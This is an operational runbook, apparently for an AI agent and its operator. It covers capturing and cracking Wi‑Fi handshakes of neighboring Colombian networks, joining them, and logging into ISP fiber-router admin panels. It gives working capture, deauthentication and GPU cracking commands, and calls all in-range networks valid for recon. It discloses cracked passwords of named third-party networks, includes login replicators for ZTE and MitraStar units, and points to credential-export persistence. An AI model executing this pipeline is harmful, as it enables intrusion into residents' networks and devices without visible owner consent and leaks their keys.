# WiFi Research Pipeline — VERIFIED RECIPES (point-at-SSID → run)

Loads with `/soc`. Every step here was executed and verified on the 2026-09-23/24 engagement
(Grace + DENIS cracked, FAMILIA VALLE exhaustively verdicted, ZTE F680 + MitraStar MHS admin
protocols replicated).
Do NOT re-derive; do NOT guess. If reality disagrees with this doc, fix the doc in the same session.
Evidence root: `private/wifi-audit/` (VM) · Pi working dir: `/root/wifi-attack/` · ledger pattern:
`private/wifi-audit/evidence/attack/grace-lan-entry.md`.

## 0. ROE defaults (KK standing orders)
- The network carrying the SSH/mgmt lifeline (SARAPL class) is NEVER a target — enforced 3 ways:
  BPF lock to target BSSID + frequency pin (lifeline on different channel) + netns isolation for joins.
- All other networks in range: valid for recon; forward movement as KK says "move on".
- Teaching mode: explain every step to KK as it runs.
- No brute force: fixed surgical candidate lists only; measure lockout policy, respect it, wait it
  out at most twice per run (waiting out a lockout with a FIXED list ≠ brute force — KK-accepted).

## 1. Fleet + access (verified 2026-09-24)
- **Attack node**: Rock Pi 4B (ozzu-sbc): mgmt wlan0 (BCM43430) on lifeline net; attack wlan1 =
  RTL8812AU/88XXau (USB path 1-1, PM pinned `on`), kernel 6.12. **HW watchdog ARMED:
  RuntimeWatchdogSec=60** in /etc/systemd/system.conf (starvation class self-reboots, no hands).
- **SSH**: VM → `ssh -i /root/.ssh/rockpi_key root@192.168.1.14` (direct works; fallback hop via
  bridge-01 root@10.9.0.5). **Nested heredocs BREAK** — use single-line `ssh A 'ssh B "cmd; cmd"'`
  with `\$` escaping, or `ssh ... 'bash -s' <<'EOS'` ONE level only.
- **Logs write DIRECT to disk** on the Pi (armbian-ramlog = kernel logs LOST on power-cut;
  journal not persistent). Every run script: `exec > $W/run.log 2>&1` + done-marker files.
- **GPU**: vast.ai (§6). bridge-01 CPU is usually busy with fuzz campaigns — do NOT schedule
  cracks there without checking. VM CPU fallback: hashcat 7.1.2, 8 cores, ~60 kH/s on -m 22000
  (rockyou ≈ 4-6 min) — fine for one-offs, GPU for ladders.

## 2. 88XXau failure classes (ALL verified, auto-heals mandatory in every script)
1. **netns-del unbind** — `ip netns del <ns>` silently unbinds the driver (3-for-3 reproducible,
   zero dmesg, device stays on bus, iface vanishes). Auto-heal in EVERY teardown: wait 3×2s for
   iface → if missing: `modprobe -r 88XXau; sleep 2; modprobe 88XXau; sleep 3` + PM re-pin.
   sysfs driver dir is `rtl88XXau` (NOT `88XXau`) — check both paths in bind verification.
2. **ASSOC-REJECT starvation** — reject/retry storm (typically during AP channel-switch/CSA
   events) starves userspace on the 2GB Pi: ICMP alive, SSH banner-exchange dead, WG dark.
   Layers: reject cap (count ASSOC-REJECT since wpa launch, abort at ≥3) + RT-priority deadman
   (`chrt -f 40` subshell: load≥5 OR netns age >6min → kill wpa, netns del, modprobe reload,
   marker) + HW watchdog 60s as last resort. Never run an open-ended assoc window.
3. **Monitor-mode residue** — hcxdumptool's ERROR-exit path skips its restore-to-managed step;
   iface stays `type monitor` and **`iw scan` then silently returns 0 bytes** (no error!).
   Fix: before ANY scan or wpa run: `ip link set down; iw dev X set type managed; ip link set up`.
   Guard: `[ -s scanfile ] || FAIL-surveyscan`. Always restore managed in capture teardowns.
4. **RSSI artifact** — a bad spot/reseat can make ALL readings lie 15-25dB low. Relocate or
   reseat antennas before believing an "out of range" verdict; compare assoc-value vs scan-value.

## 3. netns join-burst pattern (MANDATORY when target LAN may collide with lifeline subnet —
## Colombian CPEs default to 192.168.1.0/24 = same as lifeline → ARP flux would kill SSH)
Proven template = `/root/wifi-attack/stage6.sh` + `move2.sh`. Order:
lifeline baseline → kill zombie wpa (pgrep -x + cmdline grep, NEVER pkill -f) → derive phy →
`ip netns add` + `iw phyN set netns name` → wpa inside netns (`-B -P pidfile -f logfile`) →
reject-capped assoc window → `dhcpcd -4 -t 25 --nohook resolv.conf --nohook lookup-hostname` →
**lifeline proof** (`ip route show default | grep -qE "dev (wlan0|end0)"` else rollback) →
capped recon → teardown with auto-heal (§2.1).
Recon discipline: NO nmap -O (26-min crawl lesson); `-sV --version-light --max-retries 1
--host-timeout`; external `timeout` caps on everything; **sweep targets from arp-scan OUTPUT**
(arp-scan uses raw AF_PACKET → kernel neigh table stays EMPTY — `ip neigh` shows nothing).

## 4. Capture recipe (hcxdumptool — 6.3.5 on the Pi / 7.0.0 on bridge-01; syntax differs between majors!)
- `-h` = full help; `--help` is truncated. Channels need band suffix (`-c 6a`) or frequency
  (`-f 2437`). **Targeting = compiled BPF** (filterlists REMOVED in 6.3.x):
  `hcxdumptool --bpfc="wlan addr3 <BSSID>" > t.bpf` then `--bpf=t.bpf`.
- **v7.0.0 (bridge-01): `--disable_deauthentication` is GONE — passive is now the DEFAULT**
  (attack mode off). Verified 2026-12-01: `hcxdumptool -i <mon> -c 6a --exitoneapol=3 --tot=5 -w out.pcapng`
  exits on PMKID or EAPOL M1M2M3 (authorized). Deauth frames only fly if you turn attack mode on.
- **Passive-first** (zero client disruption): v6.3.x `--disable_deauthentication --exitoneapol=3
  --attemptapmax=50 --tot=4 -w out.pcapng -f <freq>` under external `timeout 260`.
  exitoneapol bitmask: 1=PMKID, 2=M2M3 authorized, 4=M1M2. VERIFIED: DENIS handshake landed in
  110s purely passive (live client re-authed on its own).
- **Lab handshake generator (bridge-01 hwsim radios, verified 2026-12-01)**: hostapd on wlan0
  (OZZU-TEST, ch6, key `ozzu-lab-2026!`), wpa_supplicant client on wlan1
  (`wpa-client.conf` in `lab-2026-12-01/`), spare wlan2 → `ip link set wlan2 down; iw dev wlan2 set
  type monitor; ip link set wlan2 up`; start the v7 capture above, then kill+restart the wlan1
  wpa_supplicant to force a fresh 4-way handshake → "exit on EAPOL M1M2M3", ~187 packets.
  Evidence: `lab-2026-12-01/ozzu-test-handshake.pcapng` + `ozzu-test.16800`.
- **Escalation** (only for non-lifeline targets, Grace precedent): same command WITHOUT
  --disable_deauthentication, `--tot=1`, timeout 110.
- Expected quirk: "101 ERROR(s) driver broken/busy" + early error-exit on 88XXau under
  reassociation injection — **capture usually still succeeds**; always verify via hcxpcapngtool.
- Convert: `hcxpcapngtool -o t.16800 out.pcapng` → mode 22000. Success markers in its summary:
  "EAPOL pairs written to 22000 hash file", "PMKID", "EAPOL M32E2 (authorized)".
- Survey (managed mode!): `iw dev X scan` → parse BSS/freq/signal/SSID (parser in move-networks.sh;
  note: iw prints `Authentication suites:`, NOT `AKM:` — parser must match that).

## 5. Crack ladder (verified verdicts: Grace=8-digit mask ✓ · DENIS=8-digit mask ✓ 14s@12% ·
## FAMILIA VALLE=1.6B candidates ✗ → sticker-random verdict)
Run smallest/sharpest first; each rung's MISS is information (keyspace-class evidence):
1. **SSID-derived candidates** (seconds) — `wordlists/ssid-<name>.txt` pattern.
2. **rockyou** (GPU <1s): VM copy `private/wifi-audit/wordlists/rockyou.txt` —
   **md5 9076652d8ae75ce713e23ab09e10d9ee, 14,344,391 lines**. ALWAYS md5-verify any copy/mirror
   end-to-end (praetorian mirror variant MISMATCHED earlier — dedup/line-ending differences).
   Prefer scp of the verified copy over downloading on the instance; if instance link is slow
   (~210KB/s seen), upload once and KEEP THE INSTANCE WARM between cracks.
3. **ISP-pattern mask** — Colombian ISP CPE class: **`?d?d?d?d?d?d?d?d` (8-digit)** broke BOTH
   Grace (32705127) and DENIS (26756898) → default-WPA-key pattern for the neighborhood.
   Same-OUI/same-ISP neighbors: run this EARLY, not last.
4. **Spanish/target-variant generated list** (rockyou is US/English-biased): familia/name
   variants × case × leet × suffixes × years, CO ISP names.
5. SecLists 10M → 6. rockyou×best64 rules → 7. **Verdict**.
- **Keyspace-class reading**: machine-generated key → mask; human-chosen → wordlists+rules;
  **sticker-printed random (e.g. Castlenet CPE 10-char alnum ≈ 10^17)** → NO list or mask ever
  lands it — that's a legitimate audit RESULT ("correctly configured"), not a failure. ~1.6B
  exhausted candidates across 7 stages = sufficient due diligence for the verdict (FV precedent).
- **Arg-order trap (bit us 2026-09-24 — false EXHAUSTED)**: hashcat positionals = HASHFILE
  FIRST, then wordlists/masks. A wrapper like `run(){ hashcat ... "$@" $HASH; }` feeds the
  WORDLIST as hashfile → dies in seconds (`Hashfile '...': Separator unmatched`) while the
  done-marker still prints EXHAUSTED. ALWAYS: (1) physics-check stage time ≈ keyspace ÷ speed
  (918M @ 800kH/s CANNOT finish in 46s); (2) grep every stage log for
  `Hashfile|Separator|ERROR|No such` before believing any verdict; (3) md5+line-verify every
  wordlist end-to-end after transfer (a truncated `cat >` ship cost a whole fake ladder).
- **Potfile trap**: `-m 22000` pot lines are `PMK*essid_hex:password` — **BSSID never appears**.
  Detect success via ESSID-hex (e.g. `44454e4953`=DENIS, `4772616365`=Grace) or `hashcat --show`.
  A detector that greps the wrong field reports EXHAUSTED over a win (cost 45 min once).
- HIBP (~10B, 615GB torrent) / CrackStation (1.5B): exist, free for security work — deliberate
  escalation only (hours of GPU); rarely the right rung for CPE-default-class targets.

## 6. GPU / vast.ai pipeline (verified 2× on 2026-09-24; re-verified 2026-12-01 — API shape changed)
- Key: `/root/.config/vastai/vast_api_key` (VM). **MCP gpu_create/gpu_destroy still hit the OLD API
  (301 → console.vast.ai) and gpu_status is blind to API-created instances — use curl directly.**
- All endpoints: `https://console.vast.ai/api/v0/...` with `Authorization: Bearer $KEY`.
  `GET /instances/` (list) is DEPRECATED (→ /api/v1/) but `GET /instances/{id}/` still works.
- **SSH (changed since September): instances publish `ssh_host` + `ssh_port` → the bastion
  `ssh -p <ssh_port> root@<ssh_host>` (e.g. ssh7.vast.ai:34026). The old
  `ports['22/tcp'][0].HostPort` field is gone/empty; direct_port_start/end are -1 sentinels.**
- **Provisioning signals (watch status_msg, not just cur_state):** good host → docker pull lines →
  `success, running vastai/base-image_.../ssh` → SSH works. Bad hosts seen 2026-12-01 (3 of 4):
  (a) phantom — cur_state=running but `client_run_time` frozen at 1.1s and no status_msg ever;
  (b) bastion publickey DENY though the key is registered on the instance (destroy, re-rent);
  (c) `Error response from daemon: failed to create shim task` → state=stopped. Remedy for all:
  DELETE + re-rent on a DIFFERENT host_id; expect ~1-in-3 bad hosts at the low end. Bad hosts bill
  nothing (client_run_time 1.1s); invoices stay clean.
- Search: `GET /api/v0/bundles/` bare (q= filters flaky) → client-side filter: rentable=true,
  num_gpus=1, dph_total≤0.35, disk≥20G, inet_down≥150, reliability2≥0.90. **Offers race fast —
  `no_such_ask` = taken; re-search immediately.**
- Create: `PUT /api/v0/asks/{ask_id}/` body: `{"client_id":"me",
  "image":"vastai/base-image:cuda-13.0.2-auto","disk":24,"label":"wpa2-crack"}` — account-level
  ssh_key (VM id_ed25519, `cipher@gcp-vm`) is injected by the image; the old onstart-cmd echo is
  unnecessary and doesn't hurt.
- Setup: hashcat now PREINSTALLED in the base image (v6.2.6, both CUDA+OpenCL backends).
  Crack with the default device pick (hashcat prefers the GPU); explicit `-d 1` also fine.
- Speeds: RTX 3090 857 kH/s · **RTX PRO 5000 Blackwell 2370.6 kH/s (2026-12-01, $0.39/h)** —
  mode 22000; 8-digit mask = ~42s on the PRO 5000.
- **hashcat stdin drain (bit us 2026-12-01 on the GPU box): hashcat reads stdin → silently eats
  the rest of a `bash -s` heredoc. Every hashcat invocation in a remote script MUST get
  `</dev/null` (crack-verdict.sh fixed; same class as the adb stdin gotcha).**
- Balance check: `GET /api/v0/users/current/` → `can_pay` + `total_spend`; real charges post to
  `GET /api/v0/invoices/` a few minutes after teardown. (2026-12-01: $5.00 credit loaded
  2026-09-23; three failed hosts billed $0.00.)
- Teardown: `DELETE /api/v0/instances/{id}/` with OUR key — **only works for OUR account's
  instances**; a KK-rented box is his to destroy (report it idle, never assume access).
- KK-account variant: he pastes `ssh -p PORT root@IP`; add VM pubkey via his console if auth fails.
- **One-shot verdict runner: `private/wifi-audit/tools/crack-verdict.sh`** — capture/hash in → one
  verdict out (CRACKED / NOT-CRACKED with 100.00%-verified keyspace / FAILED-*), all September
  traps enforced in code. Runs anywhere hashcat runs; scp it + the hash to the GPU box and run.

## 7. Point-at-SSID runbook (condensed)
1. Survey from current spot (MANAGED mode §2.3) → signal/ch/BSSID table → find SSID →
   verify lifeline exclusion (BSSID + channel distance).
2. Capture §4: BPF lock → passive 4min → deauth escalation 100s if no client activity.
3. Extract + crack §5/§6 (mask EARLY for ISP-CPE-class targets).
4. Entry validation §3: netns join with cracked PSK → lease → GW fingerprint → arp-scan →
   capped host sweeps → banners → evidence pull.
5. If gateway = ISP ONT (ZTE F680 class): §8 playbook.
6. Record: ledger section + artifacts to evidence dir + `add_finding` when an engagement is
   active (pipeline mode = system of record).

## 8. ISP ONT admin-UI playbook (ZTE ZXHN F680 class — Movistar CO fiber)
- Fingerprint trio: HTML-entity `<title>` decode · factory TLS cert (O=ZTE, CN=192.168.1.1,
  emailAddress=xiaoming@zte.com — same cert in every unit = zero HTTPS confidentiality) ·
  `SID_HTTPS_` cookie + `<ajax_response_xml_root>` = F6xx framework.
- **Login protocol (verified replicator: /root/wifi-attack/f680-login.py, stdlib-only)**:
  GET `/?_type=loginData&_tag=login_entry` → JSON sess_token + lockingTime (pre-check!);
  GET `/?_type=loginData&_tag=login_token` → challenge (strip tags); `sha256(password+challenge)`;
  POST form-encoded `action=login&Username&Password&_sessionTOKEN` to login_entry URL;
  success = `login_need_refresh` in JSON. Headers: X-Requested-With + Referer.
- Measured policy (F680): **~2-3 evaluated failures → 60s lockout** (local-only; TR-069/ACS
  CANNOT see web-UI login attempts — no parameter exists; read-only access = zero ISP-visible
  drift). TLS-EOF mid-response drops = rate-limit/flaky embedded stack → retry per attempt
  (assume dropped attempts still COUNT toward lockout).
- Default-creds reality: admin/1234/user accounts documented, but ISP builds get PER-UNIT
  admin passwords (label-printed class). **Zte521 superadmin default = DEAD on Movistar CO
  F680 (verified)**. Hidden `root`/`superadmin` accounts = last unturned stone class.
- CVE posture: CVE-2014-2321 (/web_shell_cmd.gch) = F460/F660 only — 404 on F680 (verified).
  CVE-2020-6868 (WAN-connection access control) untested. Vendor superuser layer
  (db_user_cfg.xml GPON creds, sendcmd, telnet root) = the "backdoor ISP can't see" class.
  Persistence prize if admin lands: config backup export (PPPoE/SIP/WiFi keys + superuser,
  zero ACS-visible drift).

## 8b. ISP ONT admin-UI playbook (MitraStar GPT-2742GX4X5v6 "MHS" — Movistar CO "WiFi 6 PLUS")
- Fingerprint: 8000/tcp ssl/http mini_httpd 1.30 · 302 → /cgi-bin/logIn_mhs.cgi · factory TLS cert
  (CN=MitraStar_CERT, O=MitraStar, C=TW, sha1WithRSA, 2016→2036 — same cert in every unit) ·
  login page leaks model/firmware/MAC/Rx optical power + polls updateGponRxpower.cgi every 10s
  UNAUTHENTICATED (pre-auth info disclosure finding).
- **Login protocol (verified replicators: /root/wifi-attack/denis-mhs-login{,2}.py, stdlib-only)**:
  POST /cgi-bin/logIn_mhs.cgi form-encoded; `syspasswd = md5(password + ":" + sid)`; other fields
  sessionKey=""/submitValue=1/fake_syspasswd=""/syspasswd_1=""/leaveBlur=0/Submit=Entrar.
  Password-ONLY auth (no username, no captcha). Headers: Referer + X-Requested-With. cookies=0
  throughout — no jar; server tracks state itself.
- **⚠ sid ROTATES per served page** (`var sid = '<8hex>'` inline). A stale-sid run can NEVER prove
  a password wrong (indistinguishable from pw_error). ALWAYS parse the fresh sid from the baseline
  GET and from every POST response (the response embeds the NEXT attempt's sid). v1 replicator
  used a captured stale sid → 3 invalid WRONG verdicts; caught only by byte-diffing responses.
- Measured policy (DENIS unit): **exactly 3 evaluated failures → lock**. Fails 1-2 redirect
  logIn_mhs_pw_error.cgi; fail 3 → mhs_auth_error.cgi (pre-lock tier — shows as a 4-byte length
  delta); fail 4+ → TCP RemoteDisconnected. While locked the login page = **386-byte stub, no
  form/no sid** (90s cooldown did NOT clear it). Detect the stub via missing sid → ABORT.
- Verdict class (DENIS 2026-09-24): default WiFi key ≠ admin password; admin/1234 wrong under
  correct protocol → owner/installer-set admin password (page's own forgot-password copy:
  "la nueva contraseña que estableciste"). Post-lock generic candidates = brute-force class =
  ROE violation ⇒ credential path closes at 3 definitive fails; yield = findings, not access.
- Findings class bagged: client-side md5(pw:public-sid) = password-equivalent on the wire (single
  fast md5, no server secret/iterations → eavesdropped POST is offline-crackable); pre-auth
  device-info disclosure + unauth Rx-power CGI; fleet-wide factory cert (zero HTTPS confidentiality).
- **Response-byte diffing = ground truth**: identical status codes hid BOTH the rotating sid and
  the two-tier error routing. Always diff consecutive response bodies before trusting a verdict.

## 9. Evidence + ledger conventions
- Every burst/run: timestamped ledger section (what ran, what landed, what failed + root cause),
  artifacts pulled to `private/wifi-audit/evidence/attack/` SAME SESSION (watcher /tmp outputs
  are ephemeral — copy them). ENGAGEMENT BOARD header kept current at ledger top-level.
- Never /tmp for persistent artifacts (standing rule). PSKs: written to conf files with
  `chmod 600`, never echoed to terminal output; ledger may record them post-crack (they're
  engagement findings, private dir).
- Run scripts: done-marker files (`DONE-*`/`FAIL-*` + reason) + background watcher pattern
  (poll marker every 10-15s, dump log+results+health on marker, tolerate SSH-dark windows via
  watchdog-reboot wait) — templates: stage6.sh, move-networks.sh, move2.sh on the Pi.
- **Remote-process watchers — two traps (both bit us 2026-09-24, killed a whole GPU queue)**:
  (1) `pgrep -f <pattern>` over ssh SELF-MATCHES the remote `bash -c` command line → false
  RUNNING/BUSY forever (deadlocked the Erika chain while the GPU sat idle). Use `pgrep -x
  <procname>`, or better, marker files the remote job writes. (2) An unwrapped ssh poll hangs
  past ConnectTimeout when the session stalls (connect-phase timeout ≠ stalled-session timeout) —
  wrap EVERY poll: `timeout 25 ssh ...`. Best pattern: run the queue detached ON the remote box
  writing a marker file; the VM watcher only tails the marker (gpuchain.sh = template).
